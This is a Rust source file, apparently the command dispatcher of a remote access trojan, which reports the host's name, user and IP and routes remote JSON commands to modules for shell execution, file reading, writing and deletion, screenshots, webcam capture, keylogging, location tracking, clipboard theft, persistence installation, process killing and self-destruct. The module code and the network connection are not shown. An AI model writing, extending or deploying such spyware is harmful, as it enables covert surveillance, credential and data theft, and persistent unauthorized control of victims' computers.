// src/commands.rs
use crate::modules;
use serde_json::{json, Value};

pub fn sysinfo() -> Value {
    json!({
        "hostname": hostname::get().map(|s| s.to_string_lossy().to_string()).unwrap_or_default(),
        "user": std::env::var("USERNAME").unwrap_or_default(),
        "os": std::env::consts::OS,
        "arch": std::env::consts::ARCH,
        "ip": local_ip_address::local_ip().map(|i| i.to_string()).unwrap_or_default(),
    })
}

pub async fn dispatch(cmd: Value) -> Value {
    let name = cmd.get("cmd").and_then(|v| v.as_str()).unwrap_or("");
    if name.is_empty() {
        return json!({"error": "empty command"});
    }
    let args = cmd.get("args").cloned().unwrap_or(json!({}));

    match name {
        "sysinfo" => sysinfo(),
        "shell" => modules::shell::run(args),
        "ls" => modules::files::list(args),
        "read" => modules::files::read(args),
        "write" => modules::files::write(args),
        "delete" => modules::files::delete(args),
        "screenshot" => modules::screenshot::grab(),
        "webcam" => modules::webcam::grab(),
        "keylog" => modules::keylogger::read(),
        "location" => modules::location::get(args),
        "persist" => modules::persistence::install(),
        "procs" => modules::process::list(),
        "kill" => modules::process::kill(args),
        "clipboard" => modules::clipboard::get(),
        "selfdestruct" => modules::selfdestruct::run(),
        _ => json!({"error": format!("unknown command: {name}")}),
    }
}
